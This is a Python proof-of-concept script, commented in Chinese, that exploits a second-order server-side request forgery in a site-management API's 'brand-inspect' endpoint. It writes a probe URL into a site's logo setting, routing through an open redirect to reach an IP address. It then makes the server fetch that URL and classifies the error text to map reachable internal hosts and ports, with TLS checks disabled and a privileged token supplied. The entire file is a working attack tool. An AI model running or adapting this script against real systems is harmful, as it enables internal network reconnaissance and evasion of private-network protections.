#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
站群中台 /api/sites/{id}/brand-inspect 二阶 SSRF PoC
- 先 PATCH 站点 config.logoUrl 写入探测目标（乐观锁 expectedVersion = managementVersion）
- 再 POST brand-inspect 让服务端真实抓取，按错误文本/201+hash 判读
用法:
  python brand_inspect_ssrf.py --base https://<target> --token <SUPER_TOKEN> \
      --site <SITE_ID> --url 'https://postman-echo.com/redirect-to?url=http%3A%2F%2F189.24.69.41%2F'
  python brand_inspect_ssrf.py ... --restore      # 只做 draft/discard 恢复
"""

import argparse, json, sys, datetime
import requests
from urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)


def H(token):
    return {"Authorization": "Bearer " + token, "Content-Type": "application/json"}


def get_site(s, base, site, token):
    r = s.get(f"{base}/api/sites/{site}", headers=H(token), verify=False, timeout=30)
    print(f"[GET site] {r.status_code} {r.text[:500]}")
    r.raise_for_status()
    return r.json()


def patch_logo(s, base, site, token, d, logo_url, reason="ssrf-poc"):
    cfg = {
        "internalName": d.get("internalName") or d.get("publicName") or "probe-site",
        "publicName": d.get("publicName") or "probe-site",
        "logoUrl": logo_url,
        "brandColor": d.get("brandColor") or "#ffd54a",
        "supportEmail": d.get("supportEmail") or "probe@example.com",
        # 以下字段平台会做非空/格式校验，探测时一律传空串
        "supportTg": "",
        "shareTitle": "",
        "shareDescription": "",
        "recoveryText": "",
        "ageNotice": "",
        "features": d.get("features") or {"mall": True, "urge": True, "custom": True,
                                          "comment": True, "creator": True},
        "payDisplayName": d.get("payDisplayName") or "probe-site",
        "templateKey": d.get("templateKey") or "theater-v1.1",
        "orientation": d.get("orientation") or ["男女"],
        "productionType": d.get("productionType") or ["live"],
        "visualStyle": d.get("visualStyle") or ["live_action"],
    }
    body = {"config": cfg, "expectedVersion": d["managementVersion"], "reason": reason}
    r = s.patch(f"{base}/api/sites/{site}", headers=H(token),
                data=json.dumps(body, ensure_ascii=False), verify=False, timeout=30)
    print(f"[PATCH site] {r.status_code} {r.text[:500]}")
    r.raise_for_status()
    return r.json()


def brand_inspect(s, base, site, token, expected_version):
    t0 = datetime.datetime.now()
    r = s.post(f"{base}/api/sites/{site}/brand-inspect", headers=H(token),
               data=json.dumps({"expectedVersion": expected_version}), verify=False, timeout=120)
    dt = (datetime.datetime.now() - t0).total_seconds()
    print(f"[brand-inspect] {r.status_code} ({dt:.2f}s) {r.text[:600]}")
    return r.status_code, r.text, dt


def classify(status, text, dt):
    if status == 201 and '"hash"' in text:
        return "IMAGE_OK  抓到合法图片，内容寻址落盘（可 /api/brand-assets/{hash} 回读）"
    if "请选择 PNG" in text or "请选择 PNG、JPEG" in text:
        return "HTTP_200_NON_IMAGE  端口开放 + HTTP 响应被解析（最强 200 oracle）"
    if "不允许访问内网" in text:
        return "BLOCKED_PRIVATE  被私网校验拦下"
    if "须为公开 HTTP/HTTPS" in text:
        return "BLOCKED_FORMAT  非 http(s) 或端口不在 80/443"
    if "图片读取超时" in text or "timeout" in text.lower():
        return f"TIMEOUT  ({dt:.1f}s) 目标不可达/黑洞"
    if "图片读取失败" in text:
        return "FETCH_FAIL  连接失败（端口关/被拒）"
    if any(k in text for k in ("certificate", "ENOTFOUND", "ECONNREFUSED", "EAI_AGAIN")):
        return "NODE_ERROR_LEAK  已真实建连/解析，Node 原始错误原文回显"
    return "UNKNOWN  逐条人工判读"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--token", required=True)
    ap.add_argument("--site", required=True, help="站点 id，例如 cmxxxxxxxxxxxxxxxxxxxxxx")
    ap.add_argument("--url", help="要写入 logoUrl 的探测 URL")
    ap.add_argument("--restore", action="store_true", help="只执行 draft/discard 恢复")
    a = ap.parse_args()
    base = a.base.rstrip("/")
    s = requests.Session()

    d0 = get_site(s, base, a.site, a.token)
    cfg0 = d0.get("config") or d0
    cur = d0.get("managementVersion")

    if a.restore:
        r = s.post(f"{base}/api/sites/{a.site}/draft/discard", headers=H(a.token),
                   data=json.dumps({"expectedVersion": cur, "reason": "restore"}),
                   verify=False, timeout=30)
        print(f"[discard] {r.status_code} {r.text[:400]}")
        return

    d1 = patch_logo(s, base, a.site, a.token, d0, a.url)
    cur = d1.get("managementVersion", cur + 1)
    st, tx, dt = brand_inspect(s, base, a.site, a.token, cur)
    print("判定:", classify(st, tx, dt))
    print("提示: 结束后执行 --restore 丢弃草稿，恢复原 logoUrl")


if __name__ == "__main__":
    main()